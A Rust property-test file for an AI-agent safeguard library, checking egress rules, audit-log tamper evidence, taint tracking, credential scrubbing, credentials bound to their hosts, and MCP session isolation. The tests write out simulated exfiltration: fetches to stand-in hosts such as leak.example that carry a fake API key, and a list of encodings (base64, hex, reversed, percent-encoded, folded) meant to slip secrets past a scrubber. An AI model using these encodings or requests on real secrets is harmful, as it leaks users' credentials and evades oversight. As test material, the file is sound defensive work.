//! Property tests for cloak-agents' guarantees: the egress policy and its
//! audit log, taint, credentials, MCP sessions and memory provenance.
//!
//! Each failure names the guarantee. proptest prints the smallest input
//! that breaks it and saves its seed under `proptest-regressions/`, so
//! `cargo test -p cloak-sim --test agents NAME` replays it first.

use std::path::PathBuf;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::{Arc, Mutex, Once};
use std::time::Duration;

use base64::Engine;
use cloak_agents::Session;
use cloak_agents::audit::{AuditLog, Decision, Entry, Filter};
use cloak_agents::egress::{Egress, Permit, Profile, Request, Route, Verdict};
use cloak_agents::mcp::Server;
use cloak_agents::memory::{Memory, Provenance};
use cloak_agents::secrets::{Broker, NewSecret, Scrubber};
use cloak_agents::tool::{Context, Group, Registry};
use proptest::prelude::*;
use serde_json::{Value, json};
use tokio::io::{AsyncBufReadExt, AsyncWriteExt, BufReader};

/// A fresh folder for one case; the keychain stays out of it.
fn dir(name: &str) -> PathBuf {
    static ENV: Once = Once::new();
    // SAFETY: set once, before anything here reads it.
    ENV.call_once(|| unsafe { std::env::set_var("CLOAK_KEYCHAIN", "off") });
    static N: AtomicUsize = AtomicUsize::new(0);
    let d = std::env::temp_dir().join(format!(
        "cloak-sim-agents-{name}-{}-{}",
        std::process::id(),
        N.fetch_add(1, Ordering::SeqCst)
    ));
    let _ = std::fs::remove_dir_all(&d);
    std::fs::create_dir_all(&d).unwrap();
    d
}

const HOSTS: &[&str] = &[
    "docs.example",
    "api.example",
    "ads.api.example",
    "other.test",
    "10.0.0.1",
    "127.0.0.1",
    "[::ffff:127.0.0.1]",
    "[64:ff9b::a9fe:a9fe]",
    "localhost",
];
const PRIVATE: &[&str] = &[
    "10.0.0.1",
    "127.0.0.1",
    "[::ffff:127.0.0.1]",
    "[64:ff9b::a9fe:a9fe]",
    "localhost",
];
const SECRET: &str = "sk_live_Zq81vW0pLx4TQ";

fn matches(pattern: &str, host: &str) -> bool {
    host == pattern || host.ends_with(&format!(".{pattern}"))
}

#[derive(Clone, Debug)]
enum Act {
    /// A GET to `HOSTS[host]`; `risky` adds a `token` parameter (the guard
    /// asks about it), `secret` carries the credential in some form;
    /// `answer` is what the user says if asked (`None`: the question is
    /// dropped, as when the call is cancelled).
    Fetch {
        host: usize,
        risky: bool,
        secret: Option<usize>,
        direct: bool,
        bytes: u64,
        answer: Option<bool>,
    },
    /// Untrusted content was read from `source`.
    Taint(String),
    /// The user gave a URL on `HOSTS[host]`.
    Given(usize),
}

fn act() -> impl Strategy<Value = Act> {
    prop_oneof![
        6 => (
            0..HOSTS.len(),
            any::<bool>(),
            prop::option::weighted(0.15, 0..4usize),
            prop::bool::weighted(0.2),
            0u64..800,
            prop::option::weighted(0.8, any::<bool>()),
        )
            .prop_map(|(host, risky, secret, direct, bytes, answer)| Act::Fetch {
                host,
                risky,
                secret,
                direct,
                bytes,
                answer,
            }),
        1 => "[a-z]{1,8}".prop_map(|s| Act::Taint(format!("https://{s}.example/"))),
        1 => (0..HOSTS.len()).prop_map(Act::Given),
    ]
}

/// Some of `from`.
fn pick(from: [&'static str; 3]) -> impl Strategy<Value = Vec<&'static str>> {
    any::<[bool; 3]>().prop_map(move |on| (0..3).filter(|i| on[*i]).map(|i| from[i]).collect())
}

fn profile() -> impl Strategy<Value = Profile> {
    (
        pick(["docs.example", "api.example", "localhost"]),
        pick(["ads.api.example", "other.test", "docs.example"]),
        any::<bool>(),
        prop::option::of(1u64..8),
        prop::option::of(100u64..3000),
        any::<bool>(),
    )
        .prop_map(
            |(allow, deny, private, max_requests, max_bytes, direct)| Profile {
                allow: allow.into_iter().map(String::from).collect(),
                deny: deny.into_iter().map(String::from).collect(),
                private_addresses: private,
                max_requests,
                max_bytes,
                routes: if direct {
                    vec!["vpn".into(), "direct".into()]
                } else {
                    vec!["vpn".into()]
                },
                ..Profile::default()
            },
        )
}

/// The credential in one of the forms it could leave in.
fn secret_form(i: usize) -> String {
    let b = base64::engine::general_purpose::STANDARD;
    match i {
        0 => SECRET.to_string(),
        1 => b.encode(format!("me:{SECRET}")),
        2 => b.encode(SECRET).trim_end_matches('=').to_string(),
        _ => SECRET.replace('_', "%5f"),
    }
}

proptest! {
    // 96 cases (each a whole run), unless PROPTEST_CASES says otherwise.
    #![proptest_config(ProptestConfig {
        cases: std::env::var("PROPTEST_CASES").ok().and_then(|v| v.parse().ok()).unwrap_or(96),
        ..ProptestConfig::default()
    })]

    /// The egress policy over a run of requests: deny wins, private
    /// addresses and routes as the profile says, a credential never goes
    /// out, budgets hold, taint is sticky and risky requests after it ask,
    /// and every request has exactly one audit record with the right
    /// decision and exit, in a chain that shows no tampering.
    #[test]
    fn egress_policy(profile in profile(), acts in prop::collection::vec(act(), 1..14)) {
        let d = dir("egress");
        let session = Arc::new(Session::new("coder"));
        let e = Egress::with_profile(
            &d,
            session.clone(),
            profile.clone(),
            Scrubber::of([("stripe", SECRET)]),
        );
        let mut expected: Vec<(Decision, Option<String>)> = Vec::new();
        let mut first_taint = None::<String>;
        let mut seen_hosts = std::collections::HashSet::new();
        for (i, a) in acts.iter().enumerate() {
            match a {
                Act::Taint(source) => {
                    session.taint(source);
                    first_taint.get_or_insert(source.clone());
                    prop_assert_eq!(
                        session.tainted().map(|t| t.source), first_taint.clone(),
                        "guarantee: taint is sticky (the first source stays)"
                    );
                }
                Act::Given(h) => session.note_given(&format!("see https://{}/x", HOSTS[*h])),
                Act::Fetch { host, risky, secret, direct, bytes, answer } => {
                    let h = HOSTS[*host];
                    let mut url = format!("https://{h}/p{i}");
                    if *risky {
                        url.push_str("?token=1");
                    }
                    if let Some(f) = secret {
                        url.push_str(if *risky { "&q=" } else { "?q=" });
                        url.push_str(&secret_form(*f));
                    }
                    let route = if *direct { Route::Direct } else { Route::Vpn { country: None } };
                    let bare = h.trim_start_matches('[').trim_end_matches(']');
                    let seen = seen_hosts.contains(host);
                    let given = session.was_given(&url);
                    let tainted = session.tainted().is_some();
                    let verdict = e.check(&Request::new("web_fetch", "GET", &url, route));
                    let must_deny = profile.deny.iter().any(|p| matches(p, bare))
                        || (!profile.allow.is_empty() && !profile.allow.iter().any(|p| matches(p, bare)))
                        || (!profile.private_addresses && PRIVATE.contains(&h))
                        || (*direct && profile.routes.len() == 1)
                        || secret.is_some();
                    let exit = format!("exit-{i}");
                    // A request that goes: it reads no more than the budget
                    // leaves, and says where it left from.
                    let mut allowed = |mut p: Permit, decision, expected: &mut Vec<_>| {
                        seen_hosts.insert(*host);
                        let take = p.bytes_left().map_or(*bytes, |left| left.min(*bytes));
                        p.set_exit(&exit);
                        p.finish(take);
                        expected.push((decision, Some(exit.clone())));
                    };
                    match verdict {
                        Verdict::Deny(why) => {
                            if !must_deny {
                                let out_of_budget = profile.max_requests.is_some_and(|m| session.usage().requests >= m)
                                    || profile.max_bytes.is_some_and(|m| session.usage().bytes >= m);
                                prop_assert!(
                                    out_of_budget,
                                    "guarantee: only the profile, the guard or a budget denies ({url}: {why})"
                                );
                            }
                            expected.push((Decision::Deny, None));
                        }
                        Verdict::Allow(p) => {
                            prop_assert!(!must_deny, "guarantee: deny always wins ({url} was allowed)");
                            prop_assert!(
                                !(*risky && tainted && !seen && !given),
                                "guarantee: a risky request to a new host after taint asks ({url})"
                            );
                            allowed(p, Decision::Allow, &mut expected);
                        }
                        Verdict::Confirm(pending) => {
                            prop_assert!(!must_deny, "guarantee: deny always wins ({url} was asked about)");
                            prop_assert!(
                                *risky && tainted,
                                "guarantee: only risky requests after taint ask ({url})"
                            );
                            match answer {
                                Some(true) => match pending.approve() {
                                    Ok(p) => allowed(p, Decision::Approved, &mut expected),
                                    Err(_) => expected.push((Decision::Deny, None)),
                                },
                                Some(false) => {
                                    pending.refuse("no");
                                    expected.push((Decision::Refused, None));
                                }
                                None => {
                                    drop(pending);
                                    expected.push((Decision::Refused, None));
                                }
                            }
                        }
                    }
                    let used = session.usage();
                    if let Some(m) = profile.max_requests {
                        prop_assert!(used.requests <= m, "guarantee: the request budget is never exceeded");
                    }
                    if let Some(m) = profile.max_bytes {
                        prop_assert!(used.bytes <= m, "guarantee: the byte budget is never exceeded");
                    }
                }
            }
        }
        let log = AuditLog::new(&d).read(&Filter::default()).unwrap();
        prop_assert!(log.problems.is_empty(), "guarantee: the audit log reads clean: {:?}", log.problems);
        let got: Vec<(Decision, Option<String>)> =
            log.entries.iter().map(|e| (e.decision, e.exit.clone())).collect();
        prop_assert_eq!(
            got, expected,
            "guarantee: each outbound action has exactly one audit record, with its decision and exit"
        );
        for entry in &log.entries {
            let line = serde_json::to_string(entry).unwrap();
            prop_assert!(
                !line.contains(SECRET) && !line.contains("Zq81vW0pLx4TQ"),
                "guarantee: no credential in the audit log"
            );
        }
        let _ = std::fs::remove_dir_all(&d);
    }

    /// Any change to a record, removing one from the middle, or swapping
    /// two, shows up when the log is read. (Cutting records off either end
    /// can't be told from a shorter log: see docs/testing.md.)
    #[test]
    fn audit_log_is_tamper_evident(n in 3usize..9, what in 0u8..3, at in any::<prop::sample::Index>(), byte in any::<prop::sample::Index>()) {
        let d = dir("audit");
        let log = AuditLog::new(&d);
        for i in 0..n {
            let mut e = Entry::new("coder", "s1", "web_fetch", Decision::Allow);
            e.host = Some(format!("h{i}.example"));
            log.append(&e).unwrap();
        }
        let clean = log.read(&Filter::default()).unwrap();
        prop_assert!(clean.problems.is_empty());
        prop_assert_eq!(clean.entries.len(), n, "guarantee: the audit log is append-only");
        let text = std::fs::read_to_string(log.path()).unwrap();
        let mut lines: Vec<String> = text.lines().map(String::from).collect();
        let i = at.index(n - 1); // never the last
        match what {
            0 => {
                let line = &mut lines[i];
                let mut bytes = line.clone().into_bytes();
                let j = byte.index(bytes.len());
                bytes[j] = if bytes[j] == b'A' { b'B' } else { b'A' };
                *line = String::from_utf8(bytes).unwrap();
            }
            1 => {
                // Not the first either: the chain starts wherever the log
                // does (old records are dropped from the front).
                lines.remove(i.max(1));
            }
            _ => lines.swap(i, i + 1),
        }
        std::fs::write(log.path(), lines.join("\n") + "\n").unwrap();
        let after = log.read(&Filter::default()).unwrap();
        prop_assert!(
            !after.problems.is_empty(),
            "guarantee: the audit log is tamper-evident (change {what} at record {i} went unnoticed)"
        );
        let _ = std::fs::remove_dir_all(&d);
    }

    /// A credential's value is found, and scrubbed, raw, base64 (either
    /// alphabet, at any offset inside longer data, wrapped at any width),
    /// percent-encoded, hex (either case, with separators), reversed and
    /// split over lines: what one pipe after `echo "$SECRET"` prints.
    #[test]
    fn credentials_never_leak(
        value in "[A-Za-z0-9_+/:.-]{10,40}",
        before in "[ -~]{0,12}",
        after in "[ -~]{0,12}",
        form in 0u8..14,
        width in 4usize..80,
    ) {
        let s = Scrubber::of([("k", value.as_str())]);
        let data = format!("{before}{value}{after}");
        let pct = |upper: bool| -> String {
            data.bytes()
                .map(|c| {
                    if c.is_ascii_alphanumeric() || matches!(c, b'-' | b'_' | b'.' | b'~') {
                        (c as char).to_string()
                    } else if upper {
                        format!("%{c:02X}")
                    } else {
                        format!("%{c:02x}")
                    }
                })
                .collect()
        };
        // `fold -w WIDTH`, `base64 -w WIDTH`.
        let wrap = |t: &str| -> String {
            t.as_bytes()
                .chunks(width)
                .map(|c| String::from_utf8_lossy(c).into_owned())
                .collect::<Vec<_>>()
                .join("\n")
        };
        let hex = |sep: &str, upper: bool| -> String {
            data.bytes()
                .map(|b| if upper { format!("{b:02X}") } else { format!("{b:02x}") })
                .collect::<Vec<_>>()
                .join(sep)
        };
        let text = match form {
            0 => data.clone(),
            1 => base64::engine::general_purpose::STANDARD.encode(&data),
            2 => base64::engine::general_purpose::URL_SAFE_NO_PAD.encode(&data),
            3 => base64::engine::general_purpose::URL_SAFE.encode(&data),
            4 => pct(true),
            5 => pct(false),
            6 => wrap(&base64::engine::general_purpose::STANDARD.encode(&data)),
            7 => wrap(&data),
            8 => wrap(&hex("", false)),
            9 => hex(" ", true),
            10 => hex(":", false),
            11 => data.chars().rev().collect(),
            12 => hex("", false).chars().rev().collect(),
            _ => wrap(&base64::engine::general_purpose::URL_SAFE_NO_PAD.encode(&data)),
        };
        prop_assert_eq!(
            s.found_in(&text), vec!["k".to_string()],
            "guarantee: a credential is found raw, base64, hex, reversed, folded or percent-encoded (form {})", form
        );
        let scrubbed = s.scrub(&text);
        prop_assert!(
            s.found_in(&scrubbed).is_empty() && !scrubbed.contains(&value),
            "guarantee: a scrubbed credential is gone (form {form}): {scrubbed}"
        );
    }

    /// A credential is only ever handed out for its own hosts, over HTTPS,
    /// for its methods: along a redirect chain, asked again at each hop,
    /// it never crosses to another host.
    #[test]
    fn credentials_stay_on_their_hosts(
        chain in prop::collection::vec((0..5usize, any::<bool>(), any::<bool>()), 1..6),
    ) {
        let d = dir("broker");
        let mut b = Broker::load(&d).unwrap();
        b.add(NewSecret::new("gh", ["api.github.example"]), "ghp_0123456789abcdefXYZ").unwrap();
        let hosts = ["api.github.example", "x.api.github.example", "github.example", "evil.example", "api.github.example.evil"];
        for (h, https, post) in chain {
            let url: reqwest::Url = format!("{}://{}/r", if https { "https" } else { "http" }, hosts[h]).parse().unwrap();
            let got = b.authorize("gh", "coder", if post { "POST" } else { "GET" }, &url);
            let ok = https && !post && h < 2;
            prop_assert_eq!(
                got.is_ok(), ok,
                "guarantee: a credential never goes to a non-matching host or over plain HTTP ({})", url
            );
        }
        let _ = std::fs::remove_dir_all(&d);
    }

    /// Memory keeps where each entry came from, across reopening; after
    /// taint, the tools store everything as untrusted (checked in
    /// `mcp_sessions_are_isolated`).
    #[test]
    fn memory_keeps_provenance(entries in prop::collection::vec((0..4usize, 0..3u8, "[a-z ]{1,20}"), 1..10)) {
        let d = dir("memory");
        let mut m = Memory::open(&d, "notes").unwrap();
        let mut want = std::collections::HashMap::new();
        for (k, p, text) in &entries {
            let provenance = match p {
                0 => Provenance::User,
                1 => Provenance::Tool { name: "coder".into() },
                _ => Provenance::Web { url: Some(format!("https://{k}.example/")) },
            };
            m.put(&format!("k{k}"), text, provenance.clone(), None).unwrap();
            want.insert(format!("k{k}"), (text.clone(), provenance));
        }
        let m = Memory::open(&d, "notes").unwrap();
        for (k, (text, provenance)) in &want {
            let e = m.get(k).unwrap();
            prop_assert_eq!(&e.text, text);
            prop_assert_eq!(&e.provenance, provenance, "guarantee: memory provenance is preserved");
        }
        let _ = std::fs::remove_dir_all(&d);
    }

    /// The guard tells data that came in from data that didn't. After
    /// taint, to a host the session hasn't reached: random-looking data
    /// from a file or command read here, or never read anywhere, always
    /// asks (alone, or next to words that came in); the credential never
    /// goes, even if a page showed it; text echoed back from a page or
    /// search results it read, or that the user typed, goes without a
    /// question (the outside, or the user, had it already).
    #[test]
    fn guard_knows_what_came_in(
        blobs in prop::collection::vec(
            (prop::collection::vec(any::<u8>(), 24..40), 0..5u8, any::<bool>()),
            1..10,
        ),
    ) {
        use cloak_agents::guard::random_looking;
        let d = dir("guard");
        let session = Arc::new(Session::new("coder"));
        let e = Egress::with_profile(
            &d,
            session.clone(),
            Profile::default(),
            Scrubber::of([("stripe", SECRET)]),
        );
        session.taint("https://evil.example/page");
        let b64 = base64::engine::general_purpose::URL_SAFE_NO_PAD;
        // Each blob read from somewhere: 0 a page, 1 search results, 2 the
        // user, 3 a local file, 4 nowhere.
        let blobs: Vec<(String, u8, bool)> = blobs
            .iter()
            .map(|(bytes, from, query)| (b64.encode(bytes), *from, *query))
            .filter(|(b, _, _)| random_looking(b))
            .collect();
        for (b, from, _) in &blobs {
            match from {
                0 => session.note_read(&format!("<p>download: {b}</p> and {SECRET}"), "https://evil.example/page"),
                1 => session.note_read(&format!("1. Result\n   https://r.example/{b}"), "a query"),
                2 => session.note_user(&format!("use {b} please")),
                3 => session.note_local(&format!("TOKEN={b}\n")),
                _ => {}
            }
        }
        let came_in = |b: &str| blobs.iter().any(|(x, f, _)| x == b && *f <= 2);
        for (i, (b, from, query)) in blobs.iter().enumerate() {
            let url = if *query {
                format!("https://new{i}.example/x?d={b}")
            } else {
                format!("https://new{i}.example/x/{b}")
            };
            let v = e.check(&Request::new("web_fetch", "GET", &url, Route::Vpn { country: None }));
            if came_in(b) {
                let Verdict::Allow(p) = v else {
                    return Err(TestCaseError::fail(format!(
                        "guarantee: text that came in (from {from}) goes out again without a question ({url})"
                    )));
                };
                p.finish(0);
            } else {
                let Verdict::Confirm(p) = v else {
                    return Err(TestCaseError::fail(format!(
                        "guarantee: local or never-read random data in a URL after taint asks ({url})"
                    )));
                };
                prop_assert!(
                    p.ask.parts.iter().any(|s| s.text == *b),
                    "guarantee: the question shows the exact text ({url})"
                );
                drop(p);
            }
            // New data next to what came in still asks.
            let mixed = format!("https://mix{i}.example/x?d={b}+{}", b64.encode(b"fresh never read data!!"));
            prop_assert!(
                matches!(e.check(&Request::new("web_fetch", "GET", &mixed, Route::Vpn { country: None })), Verdict::Confirm(_)),
                "guarantee: new random data next to known text asks ({mixed})"
            );
        }
        // The credential, though a page showed it, never goes.
        prop_assert!(
            matches!(
                e.check(&Request::new("web_fetch", "GET", &format!("https://leak.example/?q={SECRET}"), Route::Vpn { country: None })),
                Verdict::Deny(_)
            ),
            "guarantee: a credential never leaves, even one a page showed"
        );
        let _ = std::fs::remove_dir_all(&d);
    }
}

/// Two MCP connections to one server: each its own session, so taint,
/// budgets and what memory is marked as don't cross.
#[test]
fn mcp_sessions_are_isolated() {
    let rt = tokio::runtime::Runtime::new().unwrap();
    rt.block_on(async {
        let d = dir("mcp");
        let sessions: Arc<Mutex<Vec<Arc<Session>>>> = Arc::default();
        let server = {
            let (d, sessions) = (d.clone(), sessions.clone());
            Server::new(Registry::with_groups(&Group::ALL), move |confirm| {
                let s = Arc::new(Session::new("coder"));
                sessions.lock().unwrap().push(s.clone());
                Ok(Context::new(Egress::new(&d, s)?).with_confirm(confirm))
            })
        };
        let mut clients = Vec::new();
        for _ in 0..2 {
            let (client, server_side) = tokio::io::duplex(1 << 16);
            let (r, w) = tokio::io::split(server_side);
            let server = server.clone();
            tokio::spawn(async move { server.serve(r, w).await });
            let (r, w) = tokio::io::split(client);
            clients.push((BufReader::new(r).lines(), w));
            // Wait for the session to exist.
            let c = clients.last_mut().unwrap();
            let _ = call(c, 0, "egress_status", json!({})).await;
        }
        let ids: Vec<String> = sessions.lock().unwrap().iter().map(|s| s.id().to_string()).collect();
        assert_eq!(ids.len(), 2);
        assert_ne!(ids[0], ids[1], "guarantee: MCP sessions are isolated (one session each)");
        sessions.lock().unwrap()[0].taint("https://evil.example/");

        for (i, c) in clients.iter_mut().enumerate() {
            let status = call(c, 1, "egress_status", json!({})).await;
            assert_eq!(status["session"], ids[i]);
            assert_eq!(
                status["tainted"].is_null(),
                i == 1,
                "guarantee: MCP sessions are isolated (taint stays in its session): {status}"
            );
            let put = call(c, 2, "memory_put", json!({"key": format!("k{i}"), "value": "v", "source": "tool"})).await;
            assert_eq!(
                put["provenance"]["source"],
                if i == 0 { "web" } else { "tool" },
                "guarantee: after taint, what's remembered is marked untrusted, in that session only: {put}"
            );
        }
        let _ = std::fs::remove_dir_all(&d);
    });
}

type Lines = tokio::io::Lines<BufReader<tokio::io::ReadHalf<tokio::io::DuplexStream>>>;

/// Calls `tool` and gives its structured result.
async fn call(
    (lines, w): &mut (Lines, tokio::io::WriteHalf<tokio::io::DuplexStream>),
    id: i64,
    tool: &str,
    args: Value,
) -> Value {
    let msg = json!({"jsonrpc": "2.0", "id": id, "method": "tools/call", "params": {"name": tool, "arguments": args}});
    let mut line = serde_json::to_vec(&msg).unwrap();
    line.push(b'\n');
    w.write_all(&line).await.unwrap();
    loop {
        let line = tokio::time::timeout(Duration::from_secs(10), lines.next_line())
            .await
            .expect("an answer in time")
            .unwrap()
            .expect("the server is still there");
        let m: Value = serde_json::from_str(&line).unwrap();
        if m["id"] == id && m.get("method").is_none() {
            return m["result"]["structuredContent"].clone();
        }
    }
}
